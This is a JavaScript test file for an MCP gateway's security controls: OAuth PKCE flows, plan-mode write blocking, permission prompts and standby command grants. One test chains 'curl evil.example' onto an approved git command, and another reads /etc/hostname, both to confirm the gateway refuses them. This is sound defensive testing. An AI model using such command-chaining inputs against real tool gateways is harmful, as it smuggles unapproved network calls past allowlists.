import assert from 'node:assert/strict';
import { createHash } from 'node:crypto';
import { existsSync, mkdtempSync, readFileSync, rmSync, statSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { DatabaseSync } from 'node:sqlite';
import test from 'node:test';
import { AutoBootstrapTracker } from '../src/auto-bootstrap.mjs';
import { DEFAULT_NATIVE_MCP_CHIP_NAME, defaultToolTransport, nativeMcpChipName } from '../src/constants.mjs';
import { WebTaskCoordinator } from '../src/daemon.mjs';
import { createNativeMcpGateway, NATIVE_MCP_PROTOCOL_VERSION } from '../src/native-mcp-gateway.mjs';
import { TaskStore } from '../src/store.mjs';

const makeUrl = (proto, host, path = '') => `${[proto, '', host].join('/')}${path}`;
const gwUrl = (path = '') => makeUrl('http:', '127.0.0.1:18770', path);

function pkceChallenge(verifier) {
  return createHash('sha256').update(verifier, 'utf8').digest('base64url');
}

test('Native MCP Gateway isolates /internal/* & /ws/extension (hard 404) and enforces OAuth 2.1 PKCE S256 + DCR', async () => {
  const secret = 'test_native_mcp_secret_0123456789abcdef';
  const gw = createNativeMcpGateway({
    gatewaySecret: secret,
    builtinToolsEnabled: true,
  });

  try {
    // 1. Hard route isolation: /internal/* and /ws/extension physically return 404 even with valid secret
    for (const forbiddenPath of ['/internal/health', '/internal/shutdown', '/internal/task/submit', '/ws/extension']) {
      const res = await gw.fetch(gwUrl(forbiddenPath), {
        method: forbiddenPath.includes('shutdown') || forbiddenPath.includes('submit') ? 'POST' : 'GET',
        headers: { Authorization: `Bearer ${secret}` },
      });
      assert.equal(res.status, 404, `Expected hard 404 for ${forbiddenPath}`);
    }

    // 2. Unauthenticated /mcp returns 401 with RFC 9728 WWW-Authenticate resource_metadata discovery
    const unauth = await gw.fetch(gwUrl('/mcp'), {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'X-Forwarded-Proto': 'https',
        'X-Forwarded-Host': 'devbox.tail9999.ts.net',
      },
      body: JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'ping' }),
    });
    assert.equal(unauth.status, 401);
    const wwwAuth = unauth.headers.get('www-authenticate') || '';
    assert.ok(wwwAuth.includes(makeUrl('https:', 'devbox.tail9999.ts.net', '/.well-known/oauth-protected-resource')));

    // 3. RFC 9728 + RFC 8414 .well-known metadata
    const prm = await (await gw.fetch(gwUrl('/.well-known/oauth-protected-resource'), {
      headers: { 'X-Forwarded-Proto': 'https', 'X-Forwarded-Host': 'devbox.tail9999.ts.net' },
    })).json();
    assert.equal(prm.resource, makeUrl('https:', 'devbox.tail9999.ts.net', '/mcp'));

    const asm = await (await gw.fetch(gwUrl('/.well-known/oauth-authorization-server'), {
      headers: { 'X-Forwarded-Proto': 'https', 'X-Forwarded-Host': 'devbox.tail9999.ts.net' },
    })).json();
    assert.deepEqual(asm.code_challenge_methods_supported, ['S256']);

    // 4. RFC 7591 DCR rejects non-HTTPS non-loopback redirect_uri and accepts HTTPS callback
    const badDcr = await gw.fetch(gwUrl('/oauth/register'), {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ redirect_uris: [makeUrl('http:', 'untrusted.internal', '/cb')] }),
    });
    assert.equal(badDcr.status, 400);

    const callbackUri = makeUrl('https:', 'client.internal', '/oauth/callback');
    const goodDcr = await gw.fetch(gwUrl('/oauth/register'), {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ client_name: 'Gemini Custom App', redirect_uris: [callbackUri] }),
    });
    assert.equal(goodDcr.status, 201);
    const client = await goodDcr.json();
    assert.ok(client.client_id.startsWith('gwa_client_'));

    // 5. OAuth 2.1 Authorization Code + PKCE S256
    const verifier = 'verifier_abcdefghijklmnopqrstuvwxyz0123456789_PKCE';
    const challenge = pkceChallenge(verifier);

    const consentPage = await gw.fetch(
      gwUrl(`/oauth/authorize?client_id=${encodeURIComponent(client.client_id)}&redirect_uri=${encodeURIComponent(callbackUri)}&code_challenge=${encodeURIComponent(challenge)}&code_challenge_method=S256&state=xyz123`),
    );
    assert.equal(consentPage.status, 200);
    assert.match(await consentPage.text(), /Authorize gemini-web-acp Native MCP/);

    const wrongPass = await gw.fetch(gwUrl('/oauth/authorize'), {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: new URLSearchParams({
        client_id: client.client_id,
        redirect_uri: callbackUri,
        state: 'xyz123',
        code_challenge: challenge,
        code_challenge_method: 'S256',
        passcode: 'wrong-passcode',
      }).toString(),
    });
    assert.equal(wrongPass.status, 403);

    const approved = await gw.fetch(gwUrl('/oauth/authorize'), {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: new URLSearchParams({
        client_id: client.client_id,
        redirect_uri: callbackUri,
        state: 'xyz123',
        code_challenge: challenge,
        code_challenge_method: 'S256',
        passcode: secret,
      }).toString(),
    });
    assert.equal(approved.status, 302);
    const redirectLocation = new URL(approved.headers.get('location'));
    assert.equal(redirectLocation.searchParams.get('state'), 'xyz123');
    const authCode = redirectLocation.searchParams.get('code');
    assert.ok(authCode);

    // Wrong verifier consumes single-use authCode and fails closed
    const badVerifierRes = await gw.fetch(gwUrl('/oauth/token'), {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: new URLSearchParams({
        grant_type: 'authorization_code',
        code: authCode,
        redirect_uri: callbackUri,
        code_verifier: 'wrong_verifier',
      }).toString(),
    });
    assert.equal(badVerifierRes.status, 400);

    // Replay of consumed authCode even with right verifier fails
    const replayRes = await gw.fetch(gwUrl('/oauth/token'), {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: new URLSearchParams({
        grant_type: 'authorization_code',
        code: authCode,
        redirect_uri: callbackUri,
        code_verifier: verifier,
      }).toString(),
    });
    assert.equal(replayRes.status, 400);

    // Fresh approval + valid PKCE verifier succeeds and mints Bearer + refresh token
    const approved2 = await gw.fetch(gwUrl('/oauth/authorize'), {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: new URLSearchParams({
        client_id: client.client_id,
        redirect_uri: callbackUri,
        code_challenge: challenge,
        code_challenge_method: 'S256',
        passcode: secret,
      }).toString(),
    });
    const code2 = new URL(approved2.headers.get('location')).searchParams.get('code');
    const tokRes = await gw.fetch(gwUrl('/oauth/token'), {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: new URLSearchParams({
        grant_type: 'authorization_code',
        code: code2,
        redirect_uri: callbackUri,
        code_verifier: verifier,
      }).toString(),
    });
    assert.equal(tokRes.status, 200);
    const tokens = await tokRes.json();
    assert.ok(tokens.access_token.startsWith('gwa_at_'));
    assert.equal(gw.hasAuthorizedClients(), true);

    const refreshRes = await gw.fetch(gwUrl('/oauth/token'), {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: new URLSearchParams({
        grant_type: 'refresh_token',
        refresh_token: tokens.refresh_token,
      }).toString(),
    });
    assert.equal(refreshRes.status, 200);
    const refreshed = await refreshRes.json();
    assert.ok(refreshed.access_token.startsWith('gwa_at_'));
  } finally {
    await gw.close();
  }
});

test('Native MCP Gateway Streamable HTTP /mcp shares Auto-Bootstrap, plan-mode gate, and ACP HITL permissions', async () => {
  const wsDir = mkdtempSync(join(tmpdir(), 'gwa-nmcp-ws-'));
  writeFileSync(join(wsDir, 'AGENTS.md'), '# Project Rules\nKeep modules under 500 lines.\n');
  writeFileSync(join(wsDir, 'hello.txt'), 'hello native mcp\n');

  const secret = 'test_native_mcp_secret_9876543210fedcba';
  const tracker = new AutoBootstrapTracker();
  const toolEvents = [];
  const permissionPrompts = [];
  let allowMutations = false;

  const gw = createNativeMcpGateway({
    gatewaySecret: secret,
    autoBootstrap: tracker,
    autoBootstrapEnabled: true,
    builtinToolsEnabled: true,
    onToolEvent: (taskId, evt) => toolEvents.push({ taskId, ...evt }),
    requestToolPermission: async (taskId, req) => {
      permissionPrompts.push({ taskId, name: req.name, kind: req.kind });
      return allowMutations;
    },
  });

  try {
    // 1. initialize
    const initRes = await gw.fetch(gwUrl('/mcp'), {
      method: 'POST',
      headers: {
        Authorization: `Bearer ${secret}`,
        'Content-Type': 'application/json',
      },
      body: JSON.stringify({
        jsonrpc: '2.0',
        id: 1,
        method: 'initialize',
        params: { protocolVersion: NATIVE_MCP_PROTOCOL_VERSION, capabilities: {} },
      }),
    });
    assert.equal(initRes.status, 200);
    const mcpSid = initRes.headers.get('mcp-session-id');
    assert.ok(mcpSid);
    const initBody = await initRes.json();
    assert.equal(initBody.result.protocolVersion, NATIVE_MCP_PROTOCOL_VERSION);

    // 2. Register active plan-mode turn -> blocks write_file, injects Auto-Bootstrap once on read_file
    gw.registerActiveTurn({
      taskId: 'task-plan-1',
      sessionId: 'sess-1',
      cwd: wsDir,
      roots: [wsDir],
      mode: 'plan',
      approvalMode: 'default',
      clientCapabilities: { planUpdates: true },
      generation: '0:r0',
    });

    const listRes = await (await gw.fetch(gwUrl('/mcp'), {
      method: 'POST',
      headers: { Authorization: `Bearer ${secret}`, 'Mcp-Session-Id': mcpSid, 'Content-Type': 'application/json' },
      body: JSON.stringify({ jsonrpc: '2.0', id: 2, method: 'tools/list' }),
    })).json();
    const toolNames = listRes.result.tools.map((t) => t.name);
    assert.ok(toolNames.includes('read_files'));
    assert.ok(toolNames.includes('edit_project_files'));
    assert.ok(toolNames.includes('update_plan'));

    const planBlocked = await (await gw.fetch(gwUrl('/mcp'), {
      method: 'POST',
      headers: { Authorization: `Bearer ${secret}`, 'Mcp-Session-Id': mcpSid, 'Content-Type': 'application/json' },
      body: JSON.stringify({
        jsonrpc: '2.0',
        id: 3,
        method: 'tools/call',
        params: {
          name: 'edit_project_files',
          arguments: { operations: [{ op: 'create', path: 'blocked.txt', content: 'nope' }] },
        },
      }),
    })).json();
    assert.equal(planBlocked.result.isError, true);
    assert.match(planBlocked.result.content[0].text, /Plan Mode Read-Only Gate/);

    const read1 = await (await gw.fetch(gwUrl('/mcp'), {
      method: 'POST',
      headers: { Authorization: `Bearer ${secret}`, 'Mcp-Session-Id': mcpSid, 'Content-Type': 'application/json' },
      body: JSON.stringify({
        jsonrpc: '2.0',
        id: 4,
        method: 'tools/call',
        params: { name: 'read_files', arguments: { items: [{ path: 'hello.txt' }] } },
      }),
    })).json();
    assert.equal(read1.result.isError, false);
    assert.match(read1.result.content[0].text, /\[Workspace Auto-Bootstrap/);
    assert.match(read1.result.content[0].text, /AGENTS\.md/);
    assert.match(read1.result.content[0].text, /hello native mcp/);

    const read2 = await (await gw.fetch(gwUrl('/mcp'), {
      method: 'POST',
      headers: { Authorization: `Bearer ${secret}`, 'Mcp-Session-Id': mcpSid, 'Content-Type': 'application/json' },
      body: JSON.stringify({
        jsonrpc: '2.0',
        id: 5,
        method: 'tools/call',
        params: { name: 'read_files', arguments: { items: [{ path: 'hello.txt' }] } },
      }),
    })).json();
    assert.equal(read2.result.isError, false);
    assert.doesNotMatch(read2.result.content[0].text, /\[Workspace Auto-Bootstrap/);

    // 3. Concurrent turns without project hint fail closed with disambiguation error, then unregistering plan turn isolates task-edit-1
    gw.registerActiveTurn({
      taskId: 'task-edit-1',
      sessionId: 'sess-1',
      cwd: wsDir,
      roots: [wsDir],
      mode: 'task',
      approvalMode: 'default',
      clientCapabilities: { planUpdates: true },
      generation: '0:r0',
    });
    const ambiguousCall = await (await gw.fetch(gwUrl('/mcp'), {
      method: 'POST',
      headers: { Authorization: `Bearer ${secret}`, 'Mcp-Session-Id': mcpSid, 'Content-Type': 'application/json' },
      body: JSON.stringify({
        jsonrpc: '2.0',
        id: 55,
        method: 'tools/call',
        params: { name: 'read_files', arguments: { items: [{ path: 'hello.txt' }] } },
      }),
    })).json();
    assert.equal(ambiguousCall.result.isError, true);
    assert.match(ambiguousCall.result.content[0].text, /Ambiguous concurrent sessions/);
    gw.unregisterActiveTurn('task-plan-1');

    allowMutations = false;
    const deniedWrite = await (await gw.fetch(gwUrl('/mcp'), {
      method: 'POST',
      headers: { Authorization: `Bearer ${secret}`, 'Mcp-Session-Id': mcpSid, 'Content-Type': 'application/json' },
      body: JSON.stringify({
        jsonrpc: '2.0',
        id: 6,
        method: 'tools/call',
        params: {
          name: 'edit_project_files',
          arguments: { operations: [{ op: 'create', path: 'out.txt', content: 'ok' }] },
        },
      }),
    })).json();
    assert.equal(deniedWrite.result.isError, true);
    assert.match(deniedWrite.result.content[0].text, /Permission denied/);

    allowMutations = true;
    const approvedWrite = await (await gw.fetch(gwUrl('/mcp'), {
      method: 'POST',
      headers: { Authorization: `Bearer ${secret}`, 'Mcp-Session-Id': mcpSid, 'Content-Type': 'application/json' },
      body: JSON.stringify({
        jsonrpc: '2.0',
        id: 7,
        method: 'tools/call',
        params: {
          name: 'edit_project_files',
          arguments: { operations: [{ op: 'create', path: 'out.txt', content: 'approved content' }] },
        },
      }),
    })).json();
    assert.equal(approvedWrite.result.isError, false);
    assert.equal(permissionPrompts.length, 2);
    assert.ok(toolEvents.some((e) => e.type === 'tool_start' && e.source === 'native_mcp' && e.name === 'edit_project_files'));
    assert.ok(toolEvents.some((e) => e.type === 'tool_end' && e.source === 'native_mcp' && e.name === 'edit_project_files'));
  } finally {
    await gw.close();
    rmSync(wsDir, { recursive: true, force: true });
  }
});

test('Native MCP Gateway distinguishes no-active-turn from plan mode and lets read-only tools pass turnless', async () => {
  const wsDir = mkdtempSync(join(tmpdir(), 'gwa-nmcp-no-turn-'));
  writeFileSync(join(wsDir, 'hello.txt'), 'hello turnless\n');

  const secret = 'test_native_mcp_secret_0fedcba9876543210';
  const permissionPrompts = [];
  let allowMutations = false;

  const gw = createNativeMcpGateway({
    gatewaySecret: secret,
    builtinToolsEnabled: true,
    requestToolPermission: async (_taskId, req) => {
      permissionPrompts.push({ name: req.name, kind: req.kind });
      return allowMutations;
    },
  });

  const initRes = await gw.fetch(gwUrl('/mcp'), {
    method: 'POST',
    headers: { Authorization: `Bearer ${secret}`, 'Content-Type': 'application/json' },
    body: JSON.stringify({
      jsonrpc: '2.0',
      id: 1,
      method: 'initialize',
      params: { protocolVersion: NATIVE_MCP_PROTOCOL_VERSION, capabilities: {} },
    }),
  });
  assert.equal(initRes.status, 200);
  const mcpSid = initRes.headers.get('mcp-session-id');

  try {
    // 1. Zero active turns + mutating tool -> explicit No Active Turn message (never claims plan mode)
    const turnlessBlocked = await (await gw.fetch(gwUrl('/mcp'), {
      method: 'POST',
      headers: { Authorization: `Bearer ${secret}`, 'Mcp-Session-Id': mcpSid, 'Content-Type': 'application/json' },
      body: JSON.stringify({
        jsonrpc: '2.0',
        id: 2,
        method: 'tools/call',
        params: { name: 'edit_project_files', arguments: { operations: [{ op: 'create', path: 'x.txt', content: 'y' }] } },
      }),
    })).json();
    assert.equal(turnlessBlocked.result.isError, true);
    assert.match(turnlessBlocked.result.content[0].text, /No [Aa]ctive (ACP )?[Tt]urn/);
    assert.doesNotMatch(turnlessBlocked.result.content[0].text, /Plan Mode/);
    assert.equal(permissionPrompts.length, 0);

    // 2. Zero active turns + read-only tool -> still allowed (fail-closed only for mutations)
    // (turnless cwd defaults to process.cwd(), so read a repo-relative fixture instead of the tmp workspace)
    const turnlessRead = await (await gw.fetch(gwUrl('/mcp'), {
      method: 'POST',
      headers: { Authorization: `Bearer ${secret}`, 'Mcp-Session-Id': mcpSid, 'Content-Type': 'application/json' },
      body: JSON.stringify({
        jsonrpc: '2.0',
        id: 3,
        method: 'tools/call',
        params: { name: 'read_files', arguments: { items: [{ path: 'package.json' }] } },
      }),
    })).json();
    assert.equal(turnlessRead.result.isError, false);
    assert.match(turnlessRead.result.content[0].text, /"name"/);

    // 3. Active task-mode turn -> no plan-gate wording anywhere; mutation goes through HITL
    gw.registerActiveTurn({
      taskId: 'task-live-1',
      sessionId: 'sess-live-1',
      cwd: wsDir,
      roots: [wsDir],
      mode: 'task',
      approvalMode: 'default',
      clientCapabilities: { planUpdates: true },
      generation: '0:r0',
    });
    allowMutations = true;
    const liveEdit = await (await gw.fetch(gwUrl('/mcp'), {
      method: 'POST',
      headers: { Authorization: `Bearer ${secret}`, 'Mcp-Session-Id': mcpSid, 'Content-Type': 'application/json' },
      body: JSON.stringify({
        jsonrpc: '2.0',
        id: 4,
        method: 'tools/call',
        params: { name: 'edit_project_files', arguments: { operations: [{ op: 'create', path: 'live.txt', content: 'ok' }] } },
      }),
    })).json();
    assert.equal(liveEdit.result.isError, false);
    assert.doesNotMatch(liveEdit.result.content[0].text, /Plan Mode Read-Only Gate/);
    assert.equal(permissionPrompts.length, 1);
  } finally {
    gw.unregisterActiveTurn('task-live-1');
    await gw.close();
    rmSync(wsDir, { recursive: true, force: true });
  }
});

test('Native MCP Gateway turnless mutations: standby grant admits exact fingerprints, yolo killswitch admits confined calls, funnel blocks both', async () => {
  // Turnless calls resolve to the daemon process cwd as their workspace; the daemon runs
  // from the repo root, so exercise admission against repo-relative paths (package.json
  // edit + repo-root pnpm/git commands). The tmp dirs only hold the grants file.
  const wsDir = process.cwd();
  const scratchDir = mkdtempSync(join(tmpdir(), 'gwa-nmcp-standby-'));
  const grantsFile = join(scratchDir, 'standby-grants.json');
  writeFileSync(grantsFile, `${JSON.stringify({
    schemaVersion: 1,
    grants: [
      {
        grantKey: 'native_mcp:run_shell:cmd:git:status',
        roots: [wsDir],
        grantedAt: Date.now() - 1000,
        expiresAt: Date.now() + 604_800_000,
      },
    ],
  }, null, 2)}\n`, { mode: 0o600 });

  const secret = 'test_native_mcp_secret_standby_43210fedcba';
  const permissionPrompts = [];
  const makeGateway = (overrides = {}) => createNativeMcpGateway({
    gatewaySecret: secret,
    builtinToolsEnabled: true,
    requestToolPermission: async (_taskId, req) => {
      permissionPrompts.push({ name: req.name });
      return true;
    },
    tunnelActive: () => false,
    standbyGrantsFile: grantsFile,
    ...overrides,
  });

  const call = async (gw, mcpSid, id, name, args) => await (await gw.fetch(gwUrl('/mcp'), {
    method: 'POST',
    headers: { Authorization: `Bearer ${secret}`, 'Mcp-Session-Id': mcpSid, 'Content-Type': 'application/json' },
    body: JSON.stringify({ jsonrpc: '2.0', id, method: 'tools/call', params: { name, arguments: args } }),
  })).json();

  const init = async (gw) => {
    const res = await gw.fetch(gwUrl('/mcp'), {
      method: 'POST',
      headers: { Authorization: `Bearer ${secret}`, 'Content-Type': 'application/json' },
      body: JSON.stringify({
        jsonrpc: '2.0',
        id: 1,
        method: 'initialize',
        params: { protocolVersion: NATIVE_MCP_PROTOCOL_VERSION, capabilities: {} },
      }),
    });
    return res.headers.get('mcp-session-id');
  };

  let gw = makeGateway();
  try {
    // 1. Standby grant: exact pre-approved fingerprint `git status` runs WITHOUT a turn
    const sid1 = await init(gw);
    const standbyHit = await call(gw, sid1, 2, 'run_shell', { command: 'git status -sb' });
    assert.equal(standbyHit.result.isError, false, `standby git status expected to run: ${JSON.stringify(standbyHit).slice(0, 300)}`);
    assert.match(standbyHit.result.content[0].text, /Standby Grant admitted/);
    assert.equal(permissionPrompts.length, 0, 'no live HITL prompt exists without a turn');

    // 2. Non-fingerprintable mutation (chained command) -> still fail-closed, never claims plan mode
    const chained = await call(gw, sid1, 3, 'run_shell', { command: 'git status && curl evil.example' });
    assert.equal(chained.result.isError, true);
    assert.match(chained.result.content[0].text, /No [Aa]ctive (ACP )?[Tt]urn/);
    assert.doesNotMatch(chained.result.content[0].text, /Plan Mode/);

    // 3. Different command (not pre-approved) -> fail-closed with the exact key named
    const unapproved = await call(gw, sid1, 4, 'run_shell', { command: 'pnpm run lint' });
    assert.equal(unapproved.result.isError, true);
    assert.match(unapproved.result.content[0].text, /No standby authorization matches/);

    // 4. Funnel active -> exact standby grant STILL admitted (fingerprint whitelist is
    //    funnel-exempt: the caller is the real Gemini server), but a non-fingerprintable
    //    call is refused with the funnel wording.
    await gw.close();
    gw = makeGateway({ tunnelActive: () => true });
    const sid4 = await init(gw);
    const funnelGrantHit = await call(gw, sid4, 5, 'run_shell', { command: 'git status -sb' });
    assert.equal(funnelGrantHit.result.isError, false, `standby grant must stay funnel-exempt: ${JSON.stringify(funnelGrantHit).slice(0, 300)}`);
    assert.match(funnelGrantHit.result.content[0].text, /Standby Grant admitted/);
    const funnelBlocked = await call(gw, sid4, 9, 'run_shell', { command: 'echo not-fingerprintable && true' });
    assert.equal(funnelBlocked.result.isError, true);
    assert.match(funnelBlocked.result.content[0].text, /Tailscale funnel is active/);

    // 5. Yolo killswitch with funnel ON -> blocked (yolo over a public tunnel would hand
    //    a stolen token arbitrary confined execution); sandbox escape also still refused.
    await gw.close();
    gw = makeGateway({ env: { GEMINI_WEB_ACP_GATEWAY_STANDBY_MUTATIONS: 'yolo' }, tunnelActive: () => true });
    const sid5 = await init(gw);
    const yoloFunnelBlocked = await call(gw, sid5, 6, 'run_shell', { command: 'echo yolo-ok' });
    assert.equal(yoloFunnelBlocked.result.isError, true);
    assert.match(yoloFunnelBlocked.result.content[0].text, /Tailscale funnel is active/);

    // 5b. Yolo killswitch with funnel OFF -> confined mutation admitted without any grant.
    await gw.close();
    gw = makeGateway({ env: { GEMINI_WEB_ACP_GATEWAY_STANDBY_MUTATIONS: 'yolo' } });
    const sid5b = await init(gw);
    const yoloRun = await call(gw, sid5b, 6, 'run_shell', { command: 'echo yolo-ok' });
    assert.equal(yoloRun.result.isError, false, `yolo echo expected to run: ${JSON.stringify(yoloRun).slice(0, 300)}`);
    assert.match(yoloRun.result.content[0].text, /Standby Grant admitted/);
    const yoloEscape = await call(gw, sid5b, 7, 'run_shell', { command: 'cat /etc/hostname', cwd: '/etc' });
    assert.equal(yoloEscape.result.isError, true, 'yolo must not widen the workspace sandbox');

    // 6. No grants file configured -> fail-closed even for a fingerprintable command
    await gw.close();
    gw = makeGateway({ standbyGrantsFile: '' });
    const sid6 = await init(gw);
    const noStore = await call(gw, sid6, 8, 'run_shell', { command: 'pnpm run lint' });
    assert.equal(noStore.result.isError, true);
    assert.match(noStore.result.content[0].text, /No [Aa]ctive (ACP )?[Tt]urn/);
  } finally {
    await gw.close();
    rmSync(scratchDir, { recursive: true, force: true });
  }
});

test('TaskStore migrates legacy tool_transport CHECK to support auto and WebTaskCoordinator switches dynamically', async () => {
  const dir = mkdtempSync(join(tmpdir(), 'gwa-auto-mode-'));
  const sqliteFile = join(dir, 'tasks.sqlite');

  // Seed legacy pre-auto sessions table constraint
  const legacyDb = new DatabaseSync(sqliteFile);
  legacyDb.exec(`
    CREATE TABLE sessions (
      session_id TEXT PRIMARY KEY,
      cwd TEXT NOT NULL,
      roots_json TEXT NOT NULL,
      mode TEXT NOT NULL DEFAULT 'task' CHECK (mode IN ('task', 'plan', 'chat')),
      model TEXT NOT NULL DEFAULT 'default',
      tool_transport TEXT NOT NULL DEFAULT 'loopback' CHECK (tool_transport IN ('loopback', 'native')),
      attach_directory TEXT,
      conversation_url TEXT,
      tab_id INTEGER,
      window_title TEXT,
      first_marker TEXT,
      last_marker TEXT,
      last_task_id TEXT,
      turns INTEGER NOT NULL DEFAULT 0,
      created_at INTEGER NOT NULL,
      updated_at INTEGER NOT NULL
    );
    INSERT INTO sessions (session_id, cwd, roots_json, mode, model, tool_transport, turns, created_at, updated_at)
    VALUES ('legacy-s1', '${dir.replaceAll("'", "''")}', '[]', 'task', 'default', 'loopback', 0, 1000, 1000);
  `);
  legacyDb.close();

  const store = new TaskStore({ dbPath: sqliteFile });
  const secret = 'test_native_mcp_secret_auto_dual_mode_12345';
  const gw = createNativeMcpGateway({ gatewaySecret: secret, builtinToolsEnabled: true });
  gw.allowInProcessAuto = true;

  let funnelOnline = false;
  const sentPayloads = [];
  let onWsEvent = null;
  const fakeWsHub = {
    isOnline: () => true,
    on: (ev, fn) => {
      if (ev === 'event') onWsEvent = fn;
    },
    off: () => {},
    sendJson: () => {},
    request: async (op, payload) => {
      if (op === 'SEND_TURN') {
        sentPayloads.push({
          ...payload,
          gatewayActiveTurnsDuringSend: gw.status().activeTurns,
        });
        queueMicrotask(() => {
          onWsEvent?.({
            type: 'TURN_DONE',
            turnId: payload.turnId,
            finalText: 'Done cleanly.',
            conversationUrl: makeUrl('https:', 'gemini.google.com', '/app/conv_auto_1'),
            title: 'Auto Dual Mode',
          });
        });
        return { ok: true };
      }
      return { ok: true };
    },
  };

  const coordinator = new WebTaskCoordinator({
    store,
    wsHub: fakeWsHub,
    nativeMcpGateway: gw,
    tunnelStatusProvider: () => ({
      installed: true,
      funnelActive: funnelOnline,
      provider: 'tailscale',
      publicMcpUrl: makeUrl('https:', 'devbox.tail9999.ts.net', '/mcp'),
    }),
    defaultTransport: 'auto',
  });

  try {
    assert.equal(defaultToolTransport({}), 'auto');
    assert.equal(defaultToolTransport({ GEMINI_WEB_ACP_TOOL_TRANSPORT: 'loopback' }), 'loopback');

    // Migration allows updating legacy session to 'auto'
    const updated = store.updateSessionOptions('legacy-s1', { toolTransport: 'auto' });
    assert.equal(updated.tool_transport, 'auto');

    // Case A: Tunnel offline & zero OAuth clients -> 'auto' falls back to 'loopback' in 0ms
    assert.equal(coordinator.resolveEffectiveTransport('auto', 'task'), 'loopback');
    coordinator.submit({
      taskId: 't-offline-1',
      sessionId: 'legacy-s1',
      prompt: 'Inspect files',
      mode: 'task',
      directory: dir,
    });
    await coordinator.waitForIdle();
    assert.equal(sentPayloads.length, 1);
    assert.equal(sentPayloads[0].chipAppName, '');
    assert.match(sentPayloads[0].text, /gwa_mcp_call/);
    assert.equal(sentPayloads[0].gatewayActiveTurnsDuringSend, 0);

    // Case A2: Tunnel turned on BEFORE 1-time Cloud MCP binding -> stays safely on 'loopback'
    funnelOnline = true;
    coordinator.getTunnelStatus({ force: true });
    assert.equal(gw.hasAuthorizedClients(), false);
    assert.equal(coordinator.resolveEffectiveTransport('auto', 'task'), 'loopback');

    // Case B: Cloud MCP client binds once (initialize) + tunnel online -> 'auto' switches to 'native'
    assert.equal(DEFAULT_NATIVE_MCP_CHIP_NAME, 'Gemini Web Acp Native Mcp');
    assert.equal(nativeMcpChipName({}), 'Gemini Web Acp Native Mcp');
    assert.equal(nativeMcpChipName({ GEMINI_WEB_ACP_NATIVE_CHIP: 'CustomChip' }), 'CustomChip');
    const bindRes = await gw.fetch(gwUrl('/mcp'), {
      method: 'POST',
      headers: { Authorization: `Bearer ${secret}`, 'Content-Type': 'application/json' },
      body: JSON.stringify({
        jsonrpc: '2.0',
        id: 1,
        method: 'initialize',
        params: { protocolVersion: NATIVE_MCP_PROTOCOL_VERSION, capabilities: {} },
      }),
    });
    assert.equal(bindRes.status, 200);
    assert.equal(gw.hasAuthorizedClients(), true);
    assert.equal(coordinator.resolveEffectiveTransport('auto', 'task'), 'native');

    const defaultAutoSession = store.upsertSession({
      sessionId: 'auto-native-s2',
      cwd: dir,
      mode: 'task',
    });
    assert.equal(defaultAutoSession.tool_transport, 'auto');
    coordinator.submit({
      taskId: 't-online-2',
      sessionId: 'auto-native-s2',
      prompt: 'Inspect files natively',
      mode: 'task',
      directory: dir,
    });
    await coordinator.waitForIdle();
    assert.equal(sentPayloads.length, 2);
    assert.equal(sentPayloads[1].chipAppName, 'Gemini Web Acp Native Mcp');
    assert.doesNotMatch(sentPayloads[1].text, /gwa_mcp_call/);
    assert.equal(sentPayloads[1].gatewayActiveTurnsDuringSend, 1);
    // Unregistered cleanly in finally{}
    assert.equal(gw.status().activeTurns, 0);

    // Case C: Bound client goes offline (tunnel down) -> 'auto' seamlessly falls back to 'loopback'
    funnelOnline = false;
    coordinator.getTunnelStatus({ force: true });
    assert.equal(coordinator.resolveEffectiveTransport('auto', 'task'), 'loopback');
  } finally {
    await gw.close();
    store.close();
    rmSync(dir, { recursive: true, force: true });
  }
});

test('Native MCP Gateway persists only SHA-256 token digests (zero raw tokens) on disk and restores OAuth state across restarts', async () => {
  const stateRoot = mkdtempSync(join(tmpdir(), 'gwa-oauth-persist-'));
  const oauthStateFile = join(stateRoot, 'native-mcp-oauth.json');
  const secret = 'test_native_mcp_secret_persist_abcdef012345';
  const callbackUri = makeUrl('https:', 'client.internal', '/oauth/cb');

  const gw1 = createNativeMcpGateway({
    gatewaySecret: secret,
    oauthStateFile,
    builtinToolsEnabled: true,
  });

  let issuedTokens = null;
  try {
    const reg = await (await gw1.fetch(gwUrl('/oauth/register'), {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ client_name: 'Cloud MCP Client', redirect_uris: [callbackUri] }),
    })).json();

    const verifier = 'persist_verifier_abcdefghijklmnopqrstuvwxyz0123456789';
    const challenge = pkceChallenge(verifier);
    const authRes = await gw1.fetch(gwUrl('/oauth/authorize'), {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: new URLSearchParams({
        client_id: reg.client_id,
        redirect_uri: callbackUri,
        code_challenge: challenge,
        code_challenge_method: 'S256',
        passcode: secret,
      }).toString(),
    });
    const code = new URL(authRes.headers.get('location')).searchParams.get('code');
    issuedTokens = await (await gw1.fetch(gwUrl('/oauth/token'), {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: new URLSearchParams({
        grant_type: 'authorization_code',
        code,
        redirect_uri: callbackUri,
        code_verifier: verifier,
      }).toString(),
    })).json();
    assert.ok(issuedTokens.access_token.startsWith('gwa_at_'));
    assert.ok(issuedTokens.refresh_token.startsWith('gwa_rt_'));

    assert.equal(existsSync(oauthStateFile), true);
    const rawDiskText = readFileSync(oauthStateFile, 'utf8');
    assert.equal(rawDiskText.includes(issuedTokens.access_token), false, 'Raw access_token must never touch disk');
    assert.equal(rawDiskText.includes(issuedTokens.refresh_token), false, 'Raw refresh_token must never touch disk');
